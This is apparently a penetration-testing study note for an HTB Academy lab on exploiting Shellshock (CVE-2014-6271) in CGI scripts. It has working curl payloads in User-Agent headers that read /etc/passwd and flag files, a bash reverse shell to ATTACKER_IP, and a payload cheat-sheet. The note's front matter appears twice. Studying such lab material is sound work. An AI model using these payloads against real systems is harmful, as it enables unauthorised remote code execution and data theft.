---
tags:
  - cpts
  - penetration-testing
  - shellshock
date: "2023-10-17"
status: complete
difficulty: intermediate
---
---
tags:
  - cpts
  - penetration-testing
  - shellshock
  - cve-2014-6271
  - cgi
  - web-app-attacks
date: "2026-08-14"
status: complete
difficulty: medium
---

# 🐚 CGI Shellshock Attacks (CVE-2014-6271)

> [!ABSTRACT] Objective
> Exploit Shellshock vulnerability in CGI applications via HTTP headers to achieve remote code execution.

> [!INFO] Overview
> **Shellshock (CVE-2014-6271)** affects GNU Bash up to version 4.3, allowing command execution through environment variables in CGI applications. The vulnerability lies in Bash's improper handling of function definitions in environment variables.

---

## 🧪 HTB Academy Lab Solution

> [!SUCCESS] Lab: Shellshock Exploitation
> **Question:** "Enumerate the host, exploit the Shellshock vulnerability, and submit the contents of the flag.txt file located on the server."

> [!EXAMPLE] Step 1: CGI Script Discovery
> ```bash
> # Enumerate CGI scripts
> gobuster dir -u http://TARGET/cgi-bin/ -w /usr/share/wordlists/dirb/small.txt -x cgi
> 
> # Expected finding: access.cgi
> # URL: http://TARGET/cgi-bin/access.cgi
> ```

> [!EXAMPLE] Step 2: Vulnerability Confirmation
> ```bash
> # Test Shellshock via User-Agent header
> curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://TARGET/cgi-bin/access.cgi
> 
> # If vulnerable: /etc/passwd contents returned
> ```

> [!EXAMPLE] Step 3: Command Execution
> ```bash
> # File system exploration
> curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/ls -la /' http://TARGET/cgi-bin/access.cgi
> 
> # Find flag.txt location
> curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/find / -name "flag.txt" 2>/dev/null' http://TARGET/cgi-bin/access.cgi
> 
> # Read flag content
> curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /path/to/flag.txt' http://TARGET/cgi-bin/access.cgi
> ```

> [!EXAMPLE] Step 4: Reverse Shell (Alternative)
> ```bash
> # Setup listener
> nc -lvnp 7777
> 
> # Trigger reverse shell
> curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1' http://TARGET/cgi-bin/access.cgi
> ```
> **HTB Answer:** `[FLAG_CONTENT]` *(extract from flag.txt)*

---

## 🧠 Technical Details

> [!BUG] Vulnerability Mechanism
> ```bash
> # Vulnerable Bash function parsing
> env y='() { :;}; echo vulnerable-shellshock' bash -c "echo not vulnerable"
> 
> # Result on vulnerable system: 
> # vulnerable-shellshock
> # not vulnerable
> ```

> [!ATTENTION] CGI Attack Vector
> - **Environment variables** are processed by CGI scripts.
> - **HTTP headers** are automatically converted into environment variables by the web server.
> - **Exploitable Headers:** `User-Agent`, `Referer`, `Cookie`.
> - **Payload Structure:** Function definition `() { :; };` followed by malicious commands.

> [!EXAMPLE] Common Payloads
> ```bash
> # Command execution header
> User-Agent: () { :; }; echo ; echo ; /bin/COMMAND
> 
> # File reading
> User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd
> 
> # Reverse shell
> User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/IP/PORT 0>&1
> ```

---

## 📋 Attack Summary

> [!CHECK] Prerequisites
> - **CGI application** using Bash
> - **Vulnerable Bash version** (< 4.3 unpatched)
> - **HTTP access** to CGI scripts

> [!DANGER] Impact
> - **Remote code execution** as web server user
> - **File system access** for data exfiltration
> - **Reverse shell** for interactive access
> - **Potential privilege escalation** vector

> [!TLDR] Pro Tip
> Shellshock is common in **legacy systems and IoT devices** - always test CGI endpoints (`/cgi-bin/`) with environment variable injection when discovered during enumeration, even if the rest of the application seems modern.